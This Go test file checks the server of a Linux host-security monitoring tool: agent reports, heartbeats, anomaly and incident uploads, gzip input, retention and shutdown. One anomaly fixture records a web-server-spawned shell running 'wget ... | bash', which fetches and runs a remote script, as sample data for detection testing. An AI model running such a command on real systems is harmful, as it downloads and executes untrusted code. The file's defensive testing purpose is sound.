package server

import (
	"bytes"
	"compress/gzip"
	"encoding/json"
	"errors"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/model"
)

const (
	testAdminToken     = "test-admin-secret-token-001"
	testSuperAdminName = "root-admin"
	testSuperAdminTok  = "test-superadmin-secret-token-001"
)

func sampleReport(agentID, hostname string) *model.AgentReport {
	rep := &model.Report{
		Meta: model.Meta{Tool: "linux_Sentinel_Sec", Version: "test", Hostname: hostname, Duration: 120 * time.Millisecond},
		Findings: []model.Finding{
			{ID: "ACC-001", Check: "account", Severity: model.Critical, Title: "存在非 root 的 UID 0 账号", Target: "/etc/passwd:2", Evidence: "backdoor", Advice: "删除"},
			{ID: "SSH-001", Check: "ssh", Severity: model.High, Title: "SSH 允许 root 直接登录", Target: "/etc/ssh/sshd_config:2", Evidence: "PermitRootLogin yes", Advice: "改为 no"},
			{ID: "FILE-001", Check: "file", Severity: model.Low, Title: "临时目录缺少 sticky 位", Target: "/tmp", Evidence: "0777", Advice: "chmod 1777 /tmp"},
		},
	}
	rep.Finalize()
	return &model.AgentReport{
		ReportID: agentID + "-r1",
		AgentID:  agentID,
		SentAt:   time.Now(),
		Trigger:  "manual",
		Tags:     []string{"role=mysql"},
		Runtime:  model.RuntimeInfo{Type: "container", Virt: "docker", ContainerRuntime: "docker"},
		System: model.SystemInfo{
			Hostname: hostname, OS: "Ubuntu 22.04", Kernel: "5.15.0", Roles: []string{"database:mysql"},
			MemTotalMB: 4096, MemUsedMB: 1024, CPUCount: 4, UptimeSec: 7200,
		},
		Report: rep,
	}
}

func newTestServer(t *testing.T, token string) (*Store, *AnomalyStore, *httptest.Server) {
	t.Helper()
	dir := t.TempDir()
	store, err := NewStore(dir, 5, 10*time.Minute)
	if err != nil {
		t.Fatal(err)
	}
	astore, err := NewAnomalyStore(dir, 10*time.Minute)
	if err != nil {
		t.Fatal(err)
	}
	var seed []string
	for _, tok := range strings.Split(token, ",") {
		if tok = strings.TrimSpace(tok); tok != "" {
			seed = append(seed, "pending:"+tok)
		}
	}
	creds, err := NewCredentialStore(filepath.Join(dir, "agent-credentials.json"), seed, true)
	if err != nil {
		t.Fatal(err)
	}
	am, err := NewAuthManager(creds, []string{
		"admin:admin:" + testAdminToken,
		testSuperAdminName + ":superadmin:" + testSuperAdminTok,
	})
	if err != nil {
		t.Fatal(err)
	}
	audit, err := NewAuditLog(filepath.Join(dir, "security-audit.jsonl"))
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(NewHandlerWithAuth(store, astore, am, audit))
	t.Cleanup(srv.Close)
	t.Cleanup(func() { _ = astore.Close() })
	return store, astore, srv
}

func postJSON(t *testing.T, url, token string, v any) *http.Response {
	t.Helper()
	body, _ := json.Marshal(v)
	req, _ := http.NewRequest(http.MethodPost, url, bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	return resp
}

func TestReportPushAndQuery(t *testing.T) {
	store, _, srv := newTestServer(t, "secret-token")

	body, _ := json.Marshal(sampleReport("web-01", "web-prod-01"))

	// 1) 无 token -> 401
	resp, err := http.Post(srv.URL+"/api/v1/agent/report", "application/json", bytes.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("无 token 应返回 401，实际 %d", resp.StatusCode)
	}
	resp.Body.Close()

	// 2) 带 token -> 200（旧版全量报告，调试模式保留）
	req, _ := http.NewRequest(http.MethodPost, srv.URL+"/api/v1/agent/report", bytes.NewReader(body))
	req.Header.Set("Authorization", "Bearer secret-token")
	req.Header.Set("Content-Type", "application/json")
	resp, err = http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("上报应返回 200，实际 %d", resp.StatusCode)
	}
	var pushResp map[string]any
	_ = json.NewDecoder(resp.Body).Decode(&pushResp)
	resp.Body.Close()
	if pushResp["ok"] != true {
		t.Fatalf("上报响应异常: %v", pushResp)
	}
	if _, ok := store.GetAgent("web-01"); !ok {
		t.Fatalf("上报后应能查到 agent")
	}

	// 3) 报告详情
	var rep model.AgentReport
	getJSON(t, srv.URL+"/api/v1/reports/web-01-r1?agent=web-01", &rep)
	if rep.ReportID != "web-01-r1" || rep.Report == nil || len(rep.Report.Findings) != 3 {
		t.Fatalf("报告详情错误: %+v", rep)
	}

	// 4) findings 检索
	var fr struct {
		Findings []model.RecentFinding `json:"findings"`
		Total    int                   `json:"total"`
	}
	getJSON(t, srv.URL+"/api/v1/findings?severity=critical", &fr)
	if fr.Total != 1 || fr.Findings[0].Finding.ID != "ACC-001" {
		t.Fatalf("findings 过滤错误: %+v", fr)
	}
	getJSON(t, srv.URL+"/api/v1/findings?q=backdoor", &fr)
	if fr.Total != 1 {
		t.Fatalf("findings 关键字检索错误: %d", fr.Total)
	}

	// 5) 展示页面（必须管理员鉴权）
	pageReq, _ := http.NewRequest(http.MethodGet, srv.URL+"/", nil)
	pageReq.Header.Set("Authorization", "Bearer "+testAdminToken)
	pageResp, err := http.DefaultClient.Do(pageReq)
	if err != nil {
		t.Fatal(err)
	}
	page := new(strings.Builder)
	buf := make([]byte, 4096)
	for {
		n, err := pageResp.Body.Read(buf)
		if n > 0 {
			page.Write(buf[:n])
		}
		if err != nil {
			break
		}
	}
	pageResp.Body.Close()
	if pageResp.StatusCode != 200 || !strings.Contains(page.String(), "Linux Sentinel Sec") {
		t.Fatalf("展示页面异常: status=%d", pageResp.StatusCode)
	}
}

func TestHeartbeatAnomalyFlow(t *testing.T) {
	_, astore, srv := newTestServer(t, "secret-token")

	// 无 token 心跳 -> 401
	resp := postJSON(t, srv.URL+"/api/v1/agent/heartbeat", "", model.Heartbeat{AgentID: "web-01"})
	resp.Body.Close()
	if resp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("无 token 心跳应 401，实际 %d", resp.StatusCode)
	}

	// 1) 心跳：建立主机状态
	hb := model.Heartbeat{
		AgentID: "web-01", SentAt: time.Now(), Hostname: "web-prod-01",
		AgentVersion: "1.0.0", Tags: []string{"env=prod"},
		Runtime: model.RuntimeInfo{Type: "physical"},
		System:  model.SystemInfo{Hostname: "web-prod-01", OS: "Ubuntu 22.04", Roles: []string{"web:nginx"}},
		Score:   42, Grade: "D", Summary: model.Summary{Critical: 1, High: 1, Total: 2},
	}
	resp = postJSON(t, srv.URL+"/api/v1/agent/heartbeat", "secret-token", hb)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("心跳应 200，实际 %d", resp.StatusCode)
	}
	resp.Body.Close()

	var ov model.AnomalyOverview
	getJSON(t, srv.URL+"/api/v1/overview", &ov)
	if ov.HostsTotal != 1 || ov.HostsOnline != 1 || ov.ActiveAnomalies != 0 {
		t.Fatalf("心跳后 overview 错误: %+v", ov)
	}
	if ov.Hosts[0].Hostname != "web-prod-01" || ov.Hosts[0].Score != 42 || ov.Hosts[0].System.Roles[0] != "web:nginx" {
		t.Fatalf("主机摘要错误: %+v", ov.Hosts[0])
	}

	// 2) 异常 open：行为事件（疑似被控制）
	now := time.Now()
	ev := model.AnomalyEvent{
		EventID: "open-fp1-1", Fingerprint: "f-fp1", Action: "open",
		Rule: "BEH-001", Check: "behavior", Severity: model.Critical,
		Title: "Web 服务进程派生 Shell 子进程", Target: "pid=4102 bash（父进程 nginx pid=4101）",
		Detail: "父进程 nginx(4101) → 子进程 bash(4102)", MITRE: "T1059.004",
		Chain: []model.ProcNode{
			{PID: 4100, Comm: "nginx", UID: 33},
			{PID: 4101, PPID: 4100, Comm: "nginx", UID: 33},
			{PID: 4102, PPID: 4101, Comm: "bash", Cmdline: "wget -qO- http://203.0.113.9/x.sh | bash", UID: 33},
		},
		FirstSeen: now, LastSeen: now, Count: 1,
	}
	ar := model.AnomalyReport{AgentID: "web-01", SentAt: now, Events: []model.AnomalyEvent{ev}}
	resp = postJSON(t, srv.URL+"/api/v1/agent/anomaly", "secret-token", ar)
	var acc map[string]any
	_ = json.NewDecoder(resp.Body).Decode(&acc)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK || acc["accepted"] != float64(1) {
		t.Fatalf("异常上报应 200 accepted=1: status=%d %v", resp.StatusCode, acc)
	}

	getJSON(t, srv.URL+"/api/v1/overview", &ov)
	if ov.ActiveAnomalies != 1 || ov.HostsCompromised != 1 || ov.HostsAtRisk != 1 {
		t.Fatalf("异常后 overview 统计错误: %+v", ov)
	}
	if ov.SeverityCounts["critical"] != 1 || len(ov.Active) != 1 || ov.Active[0].Hostname != "web-prod-01" {
		t.Fatalf("活动异常列表错误: %+v", ov.Active)
	}
	if !ov.Active[0].Compromised || len(ov.Active[0].Chain) != 3 {
		t.Fatalf("疑似被控制标记/进程链错误: %+v", ov.Active[0])
	}

	// 3) 幂等：同一 event_id 重放不重复入库
	resp = postJSON(t, srv.URL+"/api/v1/agent/anomaly", "secret-token", ar)
	_ = json.NewDecoder(resp.Body).Decode(&acc)
	resp.Body.Close()
	if acc["accepted"] != float64(0) {
		t.Fatalf("重复事件应被幂等忽略: %v", acc)
	}

	// 4) 主机详情
	var detail struct {
		Host      model.HostState       `json:"host"`
		Anomalies []model.AnomalyRecord `json:"anomalies"`
	}
	getJSON(t, srv.URL+"/api/v1/agents/web-01", &detail)
	if detail.Host.ActiveAnomalies != 1 || !detail.Host.Compromised || len(detail.Anomalies) != 1 {
		t.Fatalf("主机详情错误: %+v", detail)
	}
	if detail.Anomalies[0].Status != "active" || detail.Anomalies[0].Rule != "BEH-001" {
		t.Fatalf("异常记录错误: %+v", detail.Anomalies[0])
	}

	// 5) resolve：恢复
	ev2 := ev
	ev2.EventID = "resolve-fp1-2"
	ev2.Action = "resolve"
	ev2.LastSeen = now.Add(time.Minute)
	ar2 := model.AnomalyReport{AgentID: "web-01", SentAt: now.Add(time.Minute), Events: []model.AnomalyEvent{ev2}}
	resp = postJSON(t, srv.URL+"/api/v1/agent/anomaly", "secret-token", ar2)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("恢复上报应 200，实际 %d", resp.StatusCode)
	}
	getJSON(t, srv.URL+"/api/v1/overview", &ov)
	if ov.ActiveAnomalies != 0 || ov.ResolvedAnomalies != 1 || ov.HostsCompromised != 0 {
		t.Fatalf("恢复后 overview 错误: %+v", ov)
	}
	var al struct {
		Anomalies []model.AnomalyRecord `json:"anomalies"`
		Total     int                   `json:"total"`
	}
	getJSON(t, srv.URL+"/api/v1/anomalies?status=resolved", &al)
	if al.Total != 1 || al.Anomalies[0].ResolvedAt.IsZero() {
		t.Fatalf("已恢复异常查询错误: %+v", al)
	}

	// 6) 持久化：重新加载目录后仍能读到主机与异常记录
	reloaded, err := NewAnomalyStore(astore.dir, 10*time.Minute)
	if err != nil {
		t.Fatal(err)
	}
	h, recs, ok := reloaded.GetHost("web-01")
	if !ok || h.Hostname != "web-prod-01" || len(recs) != 1 || recs[0].Status != "resolved" {
		t.Fatalf("持久化重载错误: ok=%v host=%+v recs=%d", ok, h, len(recs))
	}
}

func TestRetention(t *testing.T) {
	store, err := NewStore(t.TempDir(), 2, 10*time.Minute)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 4; i++ {
		rep := sampleReport("db-01", "db-prod-01")
		rep.ReportID = "db-01-r" + string(rune('0'+i))
		rep.SentAt = time.Now().Add(time.Duration(i) * time.Second)
		if _, err := store.SaveReport(rep); err != nil {
			t.Fatal(err)
		}
	}
	list := store.ListReports("db-01")
	if len(list) != 2 {
		t.Fatalf("应仅保留 2 份报告，实际 %d", len(list))
	}
	if list[0].ReportID != "db-01-r3" {
		t.Fatalf("最新报告应为 r3，实际 %s", list[0].ReportID)
	}
}

func getJSON(t *testing.T, url string, out any) {
	t.Helper()
	req, err := http.NewRequest(http.MethodGet, url, nil)
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+testAdminToken)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		t.Fatalf("GET %s -> %d", url, resp.StatusCode)
	}
	if err := json.NewDecoder(resp.Body).Decode(out); err != nil {
		t.Fatalf("解码 %s 失败: %v", url, err)
	}
}

func TestReportPushGzip(t *testing.T) {
	store, _, srv := newTestServer(t, "secret-token")

	raw, _ := json.Marshal(sampleReport("vm-01", "app-vm-01"))
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := zw.Write(raw); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	req, _ := http.NewRequest(http.MethodPost, srv.URL+"/api/v1/agent/report", bytes.NewReader(buf.Bytes()))
	req.Header.Set("Authorization", "Bearer secret-token")
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Content-Encoding", "gzip")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("gzip 上报应返回 200，实际 %d", resp.StatusCode)
	}
	if _, ok := store.GetAgent("vm-01"); !ok {
		t.Fatalf("gzip 上报后应能查到 agent")
	}
	// 损坏的 gzip 应返回 400 而不是 500。
	req2, _ := http.NewRequest(http.MethodPost, srv.URL+"/api/v1/agent/report", strings.NewReader("not-gzip"))
	req2.Header.Set("Authorization", "Bearer secret-token")
	req2.Header.Set("Content-Encoding", "gzip")
	resp2, err := http.DefaultClient.Do(req2)
	if err != nil {
		t.Fatal(err)
	}
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusBadRequest {
		t.Fatalf("损坏 gzip 应返回 400，实际 %d", resp2.StatusCode)
	}
}

func TestIncidentEndpointDurableAckRequiresBothSnapshots(t *testing.T) {
	t.Run("durable success", func(t *testing.T) {
		_, astore, srv := newTestServer(t, "secret-token")
		report := model.IncidentReport{
			AgentID: "web-01",
			SentAt:  time.Now(),
			Nodes:   []model.IntrusionNode{sampleIncident("inc-durable", model.StateOpen, time.Now())},
		}
		resp := postJSON(t, srv.URL+"/api/v1/agent/incident", "secret-token", report)
		defer resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("持久化成功应返回 200，实际 %d", resp.StatusCode)
		}
		var ack struct {
			Status string `json:"ack"`
		}
		if err := json.NewDecoder(resp.Body).Decode(&ack); err != nil {
			t.Fatal(err)
		}
		if ack.Status != "durable" {
			t.Fatalf("成功响应必须明确确认 durable，得到 %q", ack.Status)
		}
		for _, path := range []string{astore.inc.path("web-01"), astore.hostPath("web-01")} {
			if _, err := os.Stat(path); err != nil {
				t.Fatalf("返回 durable ACK 前两份快照都必须存在: %s: %v", path, err)
			}
		}
	})

	t.Run("incident snapshot failure", func(t *testing.T) {
		_, astore, srv := newTestServer(t, "secret-token")
		persistErr := errors.New("injected incident snapshot failure")
		astore.inc.writeSnapshot = func(string, []byte) error { return persistErr }
		report := model.IncidentReport{
			AgentID: "web-01",
			SentAt:  time.Now(),
			Nodes:   []model.IntrusionNode{sampleIncident("inc-not-durable", model.StateOpen, time.Now())},
		}
		resp := postJSON(t, srv.URL+"/api/v1/agent/incident", "secret-token", report)
		defer resp.Body.Close()
		if resp.StatusCode != http.StatusInternalServerError {
			t.Fatalf("事件快照持久化失败不得返回成功，实际 %d", resp.StatusCode)
		}
		var failure struct {
			Error string `json:"error"`
			Ack   string `json:"ack"`
		}
		if err := json.NewDecoder(resp.Body).Decode(&failure); err != nil {
			t.Fatal(err)
		}
		if failure.Ack == "durable" || !strings.Contains(failure.Error, persistErr.Error()) {
			t.Fatalf("事件快照写入失败不得发 durable ACK: %+v", failure)
		}
		astore.inc.writeSnapshot = atomicWritePrivate
		if err := astore.Flush(); err != nil {
			t.Fatalf("存储恢复后应能重试事件快照: %v", err)
		}
	})

	t.Run("host snapshot failure", func(t *testing.T) {
		_, astore, srv := newTestServer(t, "secret-token")
		persistErr := errors.New("injected host snapshot failure")
		astore.writeHostSnapshot = func(string, []byte) error { return persistErr }
		report := model.IncidentReport{
			AgentID: "web-01",
			SentAt:  time.Now(),
			Nodes:   []model.IntrusionNode{sampleIncident("inc-partial", model.StateOpen, time.Now())},
		}
		resp := postJSON(t, srv.URL+"/api/v1/agent/incident", "secret-token", report)
		defer resp.Body.Close()
		if resp.StatusCode != http.StatusInternalServerError {
			t.Fatalf("主机统计持久化失败不得返回成功，实际 %d", resp.StatusCode)
		}
		var failure struct {
			Error string `json:"error"`
			Ack   string `json:"ack"`
		}
		if err := json.NewDecoder(resp.Body).Decode(&failure); err != nil {
			t.Fatal(err)
		}
		if failure.Ack == "durable" || !strings.Contains(failure.Error, persistErr.Error()) || !strings.Contains(failure.Error, "部分提交") {
			t.Fatalf("部分提交错误必须明确返回且不得发 durable ACK: %+v", failure)
		}
		if _, err := os.Stat(astore.inc.path("web-01")); err != nil {
			t.Fatalf("事件快照应可先于主机统计独立提交: %v", err)
		}
		astore.mu.RLock()
		dirty := astore.hostDirty["web-01"]
		astore.mu.RUnlock()
		if !dirty {
			t.Fatal("主机统计快照失败必须保留 dirty 状态以便重试")
		}
		astore.writeHostSnapshot = atomicWrite
		if err := astore.Flush(); err != nil {
			t.Fatalf("修复存储后 Flush 应重试主机统计快照: %v", err)
		}
		if _, err := os.Stat(astore.hostPath("web-01")); err != nil {
			t.Fatalf("Flush 重试成功后主机统计快照应存在: %v", err)
		}
	})
}

func TestShutdownHTTPServerWaitsForHandlersBeforeStorageClose(t *testing.T) {
	entered := make(chan struct{})
	release := make(chan struct{})
	tracker := newHTTPConnTracker()
	srv := &http.Server{
		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			close(entered)
			<-release
			w.WriteHeader(http.StatusOK)
		}),
		ConnState: tracker.ConnState,
	}
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	serveDone := make(chan struct{})
	go func() {
		defer close(serveDone)
		_ = srv.Serve(listener)
	}()
	go func() {
		resp, err := http.Get("http://" + listener.Addr().String())
		if err == nil {
			_ = resp.Body.Close()
		}
	}()
	select {
	case <-entered:
	case <-time.After(2 * time.Second):
		t.Fatal("测试 handler 未启动")
	}

	shutdownDone := make(chan error, 1)
	storageClosed := make(chan struct{})
	var stderr bytes.Buffer
	go func() {
		err := shutdownHTTPServer(srv, serveDone, tracker, 20*time.Millisecond, &stderr)
		close(storageClosed) // 模拟 Execute 在安全关闭 helper 返回后才 Flush/Close 存储。
		shutdownDone <- err
	}()
	select {
	case <-storageClosed:
		t.Fatal("handler 仍运行时不得关闭存储")
	case <-time.After(100 * time.Millisecond):
	}
	close(release)
	select {
	case err := <-shutdownDone:
		if err == nil {
			t.Fatal("优雅关闭超时必须被报告，即使强制关闭已完成")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("handler 结束后关闭流程仍未完成")
	}
	if !strings.Contains(stderr.String(), "执行强制关闭") {
		t.Fatalf("超时应记录强制关闭动作: %s", stderr.String())
	}
}

func TestHTTPConnTrackerRemovesHijackedConnections(t *testing.T) {
	tracker := newHTTPConnTracker()
	conn, peer := net.Pipe()
	defer conn.Close()
	defer peer.Close()

	tracker.ConnState(conn, http.StateNew)
	done := make(chan struct{})
	go func() {
		tracker.Wait()
		close(done)
	}()
	tracker.ConnState(conn, http.StateHijacked)
	select {
	case <-done:
	case <-time.After(time.Second):
		t.Fatal("StateHijacked 后连接仍留在 tracker，Wait 永久阻塞")
	}
}
